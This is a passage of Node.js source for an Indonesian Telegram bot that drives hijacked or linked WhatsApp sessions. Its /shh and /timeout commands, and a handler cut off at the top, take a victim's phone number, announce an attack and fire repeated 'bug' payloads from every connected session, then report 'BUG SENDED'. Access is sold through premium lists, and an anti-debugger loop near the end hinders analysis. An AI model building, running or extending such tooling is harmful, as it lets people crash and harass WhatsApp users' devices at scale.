  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const jid = `${formattedNumber}@s.whatsapp.net`;

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(chatId, "⚠️ Tidak ada bot terhubung. Gunakan /addbot");
    }

    const statusMsg = await bot.sendMessage(
      chatId,
      `Menyiapkan serangan ke ${formattedNumber}...`
    );

    let successCount = 0;
    let failCount = 0;


    for (const [botNum, sock] of sessions.entries()) {
      try {
        if (!sock?.user) {
          console.log(`Bot ${botNum} offline`);
          failCount++;
          continue;
        }  
        
        await delay(sock, jid);
  
        successCount++;

      } catch (outerError) {
        failCount++;
        console.error(`[Bot ${botNum}] Error fatal:`, outerError);
      }
    }

    
    await bot.deleteMessage(chatId, statusMsg.message_id);
    await bot.sendPhoto(
  chatId,
  image,
  {
    caption: `<pre><b>BUG SENDED</b>\n 
╭────────────────
│<b>TARGET</b>: ${formattedNumber}
│<b>STATUS</b>: DONE
╰────────────────
</pre>`,
    parse_mode: 'HTML',
    reply_markup: {  
      inline_keyboard: [
        [
 { text: 'Info Script', url: `https://t.me/DepayInformation` }, { text: 'Cek Target', url: `https://wa.me/${formattedNumber}` }         
        ]
      ]
    }
  }
);
  } catch (mainError) {
    console.error("Main Error:", mainError);
    await bot.sendMessage(
      chatId,
      "💥 Error sistem. Coba lagi nanti."
    );
  }
});

bot.onText(/\/shh (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;

  if (!premiumUsers.includes(msg.from.id)) {
    return resricted(msg.from.id);
  }
  
  const [targetNumber, ...messageWords] = match[1].split(" ");
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const jid = `${formattedNumber}@s.whatsapp.net`;

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(chatId, "⚠️ Tidak ada bot terhubung. Gunakan /addbot");
    }

    const statusMsg = await bot.sendMessage(
      chatId,
      `Menyiapkan serangan ke ${formattedNumber}...`
    );

    let successCount = 0;
    let failCount = 0;


    for (const [botNum, sock] of sessions.entries()) {
      try {
        if (!sock?.user) {
          console.log(`Bot ${botNum} offline`);
          failCount++;
          continue;
        }  
        
        await delay(sock, jid);
        await delay(sock, jid);
  
        successCount++;

      } catch (outerError) {
        failCount++;
        console.error(`[Bot ${botNum}] Error fatal:`, outerError);
      }
    }

    
    await bot.deleteMessage(chatId, statusMsg.message_id);
    await bot.sendPhoto(
  chatId,
  image,
  {
    caption: `<pre><b>BUG SENDED</b>\n 
╭────────────────
│<b>TARGET</b>: ${formattedNumber}
│<b>STATUS</b>: DONE
╰────────────────
</pre>`,
    parse_mode: 'HTML',
    reply_markup: {  
      inline_keyboard: [
        [
 { text: 'Info Script', url: `https://t.me/DepayInformation` }, { text: 'Cek Target', url: `https://wa.me/${formattedNumber}` }         
        ]
      ]
    }
  }
);
  } catch (mainError) {
    console.error("Main Error:", mainError);
    await bot.sendMessage(
      chatId,
      "💥 Error sistem. Coba lagi nanti."
    );
  }
});

bot.onText(/\/timeout (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;

  if (!premiumUsers.includes(msg.from.id)) {
    return resricted(msg.from.id);
  }
  
  const [targetNumber, ...messageWords] = match[1].split(" ");
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const jid = `${formattedNumber}@s.whatsapp.net`;

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(chatId, "⚠️ Tidak ada bot terhubung. Gunakan /addbot");
    }

    const statusMsg = await bot.sendMessage(
      chatId,
      `Menyiapkan serangan ke ${formattedNumber}...`
    );

    let successCount = 0;
    let failCount = 0;


    for (const [botNum, sock] of sessions.entries()) {
      try {
        if (!sock?.user) {
          console.log(`Bot ${botNum} offline`);
          failCount++;
          continue;
        }  
        
        await delay(sock, jid);
        await delay(sock, jid);
        await delay(sock, jid);
  
        successCount++;

      } catch (outerError) {
        failCount++;
        console.error(`[Bot ${botNum}] Error fatal:`, outerError);
      }
    }

    
    await bot.deleteMessage(chatId, statusMsg.message_id);
    await bot.sendPhoto(
  chatId,
  image,
  {
    caption: `<pre><b>BUG SENDED</b>\n 
╭────────────────
│<b>TARGET</b>: ${formattedNumber}
│<b>STATUS</b>: DONE
╰────────────────
</pre>`,
    parse_mode: 'HTML',
    reply_markup: {  
      inline_keyboard: [
        [
 { text: 'Info Script', url: `https://t.me/DepayInformation` }, { text: 'Cek Target', url: `https://wa.me/${formattedNumber}` }         
        ]
      ]
    }
  }
);
  } catch (mainError) {
    console.error("Main Error:", mainError);
    await bot.sendMessage(
      chatId,
      "💥 Error sistem. Coba lagi nanti."
    );
  }
});

bot.onText(/\/cekidch (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const channelLink = match[1] ? match[1].trim() : null;
  if (!channelLink) {
    return await bot.sendMessage(chatId, `Example: /cekidch <link>`);
  }

  const matched = channelLink.match(/\/channel\/(.+)/);
  if (matched && matched[1]) {
    try {
      if (sessions.size === 0) {
        return bot.sendMessage(
          chatId,
          "Tidak ada bot WhatsApp yang terhubung. Silakan hubungkan bot terlebih dahulu dengan /addbot"
        );
      }
      const groupCode = matched[1];
      const sock = sessions.values().next().value;
      const channelInfo = await sock
        .newsletterMetadata(`invite`, groupCode)
        .catch((e) => {
          throw "Invalid channel link";
        });
      await bot.sendMessage(
        chatId,
        `
ID: ${channelInfo.id}
Name: ${channelInfo.name}`
      );
    } catch (err) {
      console.error(err);
      await bot.sendMessage(
        chatId,
        "Terjadi kesalahan saat memproses permintaan."
      );
    }
  } else {
    return bot.sendMessage(chatId, "Invalid channel link format.");
  }
});

bot.onText(/\/addprem(?:\s(.+))?/i, (msg, match) => {
    const chatId = msg.chat.id;
    const senderId = msg.from.id;
    if (!isOwner(msg.from.id) && !adminUsers.includes(senderId)) {
        return resricted(msg.from.id);
    }
  
    if (!match[1]) {
        return bot.sendMessage(chatId, "❌ Missing input. Please provide a user ID. Example: /addprem 6843967527.");
    }
  
    const userId = parseInt(match[1].replace(/[^0-9]/g, ''));
    if (!/^\d+$/.test(userId)) {
        return bot.sendMessage(chatId, "❌ Invalid input. Example: /addprem 6843967527.");
    }
  
    if (!premiumUsers.includes(userId)) {
        premiumUsers.push(userId);
        savePremiumUsers();
        console.log(`${senderId} Added ${userId} To Premium`)
        bot.sendMessage(chatId, `✅ User ${userId} has been added to the premium list.`);
    } else {
        bot.sendMessage(chatId, `❌ User ${userId} is already a premium user.`);
    }
  });
  bot.onText(/\/addadmin(?:\s(.+))?/i, (msg, match) => {
    const chatId = msg.chat.id;
    const senderId = msg.from.id;
    if (!isOwner(senderId)) {
        return resricted(msg.from.id);
    }
  
    if (!match[1]) {
        return bot.sendMessage(chatId, "❌ Missing input. Please provide a user ID. Example: /addadmin 6843967527.");
    }
  
    const userId = parseInt(match[1].replace(/[^0-9]/g, ''));
    if (!/^\d+$/.test(userId)) {
        return bot.sendMessage(chatId, "❌ Invalid input. Example: /addadmin 6843967527.");
    }
  
    if (!adminUsers.includes(userId)) {
        adminUsers.push(userId);
        saveAdminUsers();
        console.log(`${senderId} Added ${userId} To Admin`)
        bot.sendMessage(chatId, `✅ User ${userId} has been added as an admin.`);
    } else {
        bot.sendMessage(chatId, `❌ User ${userId} is already an admin.`);
    }
  });
  bot.onText(/\/delprem(?:\s(.+))?/i, (msg, match) => {
    const chatId = msg.chat.id;
    const senderId = msg.from.id;
    if (!isOwner(msg.from.id) && !adminUsers.includes(senderId)) {
        return resricted(msg.from.id);
    }
  
    if (!match[1]) {
        return bot.sendMessage(chatId, "❌ Missing input. Please provide a user ID. Example: /delprem 6843967527.");
    }
  
    const userId = parseInt(match[1].replace(/[^0-9]/g, ''));
    if (premiumUsers.includes(userId)) {
        premiumUsers = premiumUsers.filter(id => id !== userId);
        savePremiumUsers();
        console.log(`${senderId} Deleted ${userId} From Premium`)
        bot.sendMessage(chatId, `✅ User ${userId} has been removed from the premium list.`);
    } else {
        bot.sendMessage(chatId, `❌ User ${userId} is not a premium user.`);
    }
  });
  bot.onText(/\/deladmin(?:\s(.+))?/i, (msg, match) => {
    const chatId = msg.chat.id;
    const senderId = msg.from.id;
    if (!isOwner(msg.from.id) && !adminUsers.includes(senderId)) {
        return resricted(msg.from.id);
    }
    if (!match[1]) {
        return bot.sendMessage(chatId, "❌ Missing input. Please provide a user ID. Example: /deladmin 6843967527.");
    }
    const userId = parseInt(match[1].replace(/[^0-9]/g, ''));
    if (adminUsers.includes(userId)) {
        adminUsers = adminUsers.filter(id => id !== userId);
        saveAdminUsers();
        console.log(`${senderId} Deleted ${userId} From Admin`)
        bot.sendMessage(chatId, `✅ User ${userId} has been removed from the admin list.`);
    } else {
        bot.sendMessage(chatId, `❌ User ${userId} is not an admin.`);
    }
  });
bot.onText(/\/listprem/, (msg) => {
  const chatId = msg.chat.id;

if (!isOwner(msg.from.id) && !adminUsers.includes(senderId)) {
        return resricted(msg.from.id);
    }
  

  const premiumList = premiumUsers
    .map((id, index) => `${index + 1}. ${id}`)
    .join("\n");

  bot.sendMessage(
    chatId,
    `Daftar Pengguna Premium:\n${premiumList || "Tidak ada pengguna premium."}`,
    { parse_mode: "HTML" }
  );
});
bot.onText(/\/listadmin/, (msg) => {
  const chatId = msg.chat.id;

  if (!isOwner(msg.from.id) && !adminUsers.includes(senderId)) {
        return resricted(msg.from.id);
    }
  

  const premiumList = adminUsers
    .map((id, index) => `${index + 1}. ${id}`)
    .join("\n");

  bot.sendMessage(
    chatId,
    `Daftar Admin:\n${premiumList || "Tidak ada pengguna premium."}`,
    { parse_mode: "Markdown" }
  );
});
bot.onText(/^\/cekid(\s|$)/i, async (msg) => {
const chatId = msg.chat.id;
const user = msg.from;
const text = `USERNAME : ${user.username ? '@' + user.username : 'Tidak ada'}
ID : <code>${chatId}</code>`;
bot.sendMessage(msg.chat.id, text, {
        parse_mode: 'HTML',
        reply_to_message_id: msg.message_id
    });
});
bot.onText(/\/tourl/i, async (msg) => {
    const chatId = msg.chat.id;
    
    
    if (!msg.reply_to_message || (!msg.reply_to_message.document && !msg.reply_to_message.photo && !msg.reply_to_message.video)) {
        return bot.sendMessage(chatId, "❌ Silakan reply sebuah file/foto/video dengan command /tourl");
    }

    const repliedMsg = msg.reply_to_message;
    let fileId, fileName;

    
    if (repliedMsg.document) {
        fileId = repliedMsg.document.file_id;
        fileName = repliedMsg.document.file_name || `file_${Date.now()}`;
    } else if (repliedMsg.photo) {
        fileId = repliedMsg.photo[repliedMsg.photo.length - 1].file_id;
        fileName = `photo_${Date.now()}.jpg`;
    } else if (repliedMsg.video) {
        fileId = repliedMsg.video.file_id;
        fileName = `video_${Date.now()}.mp4`;
    }

    try {
        
        const processingMsg = await bot.sendMessage(chatId, "⏳ Mengupload ke Catbox...");

        
        const fileLink = await bot.getFileLink(fileId);
        const response = await axios.get(fileLink, { responseType: 'stream' });

        
        const form = new FormData();
        form.append('reqtype', 'fileupload');
        form.append('fileToUpload', response.data, {
            filename: fileName,
            contentType: response.headers['content-type']
        });

        const { data: catboxUrl } = await axios.post('https://catbox.moe/user/api.php', form, {
            headers: form.getHeaders()
        });

        
        await bot.editMessageText(`✅ Upload berhasil!\n📎 URL: ${catboxUrl}`, {
            chat_id: chatId,
            message_id: processingMsg.message_id
        });

    } catch (error) {
        console.error(error);
        bot.sendMessage(chatId, "❌ Gagal mengupload file ke Catbox");
    }
});
bot.onText(/\/spotify(?:\s+)(.+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const url = match[1]?.trim();

  try {
    if (!url) {
      return bot.sendMessage(
        chatId,
        '❌ Masukkan URL Spotify yang valid!\nContoh: /spotify https://open.spotify.com/track/...',
        {reply_to_message_id: msg.message_id}
      );
    }

    const processingMsg = await bot.sendMessage(
      chatId,
      '⏳ Memproses permintaan...',
      {reply_to_message_id: msg.message_id}
    );

    const result = await spotifyDown(url);
    
    if (!result.status || !result.data) {
      return bot.editMessageText(
        result.message || '❌ Gagal memproses lagu',
        {
          chat_id: chatId,
          message_id: processingMsg.message_id
        }
      );
    }

    
    await bot.editMessageText(
      `🎵 *${result.data.title}*\n👤 ${result.data.artist}\n⏱ ${result.data.duration}`,
      {
        chat_id: chatId,
        message_id: processingMsg.message_id,
        parse_mode: 'Markdown'
      }
    );

    
    await bot.sendAudio(
      chatId,
      result.data.url,
      {
        title: result.data.title,
        performer: result.data.artist,
        thumb: result.data.thumbnail,
        caption: `✅ Berhasil!\n${result.data.title} - ${result.data.artist}`,
        parse_mode: 'Markdown'
      }
    );

    
    await bot.deleteMessage(chatId, processingMsg.message_id);

  } catch(error) {
    console.error('Handler Error:', error);
    bot.sendMessage(
      chatId,
      '❌ Terjadi kesalahan sistem',
      {reply_to_message_id: msg.message_id}
    );
  }
});
bot.onText(/\/listbot|devices/, async (msg) => {
  const chatId = msg.chat.id;
  const senderid = msg.from.id;

  if (!adminUsers.includes(senderid)) {
    return resricted(msg.from.id);
  }

  try {
  initializeWhatsAppConnections()
    if (sessions.size === 0) {
      return bot.sendMessage(
        chatId,
        "Tidak ada bot WhatsApp yang terhubung. Silakan hubungkan bot terlebih dahulu dengan /addbot"
      );
    }

    let botList =
      "╭─────────────────\n│    *DAFTAR BOT*    \n│────────────────\n";
    let index = 1;

    for (const [botNumber, sock] of sessions.entries()) {
      const status = sock.user ? "Terhubung" : "Tidak Terhubung";
      botList += `│ ${index}. ${botNumber}\n│    Status: ${status}\n│\n`;
      index++;
    }

    botList += `│ Total: ${sessions.size} bot\n╰─────────────────`;

    await bot.sendMessage(chatId, botList, { parse_mode: "Markdown" });
  } catch (error) {
    console.error("Error in listbot:", error);
    await bot.sendMessage(
      chatId,
      "Terjadi kesalahan saat mengambil daftar bot. Silakan coba lagi."
    );
  }
});
//================================================//
function detectDebugger() {
  const start = Date.now();
  debugger;
  if (Date.now() - start > 100) {
    console.error("Debugger detected! Exiting...");
    process.exit(1);
  }
}

setInterval(detectDebugger, 5000);
//==============================================//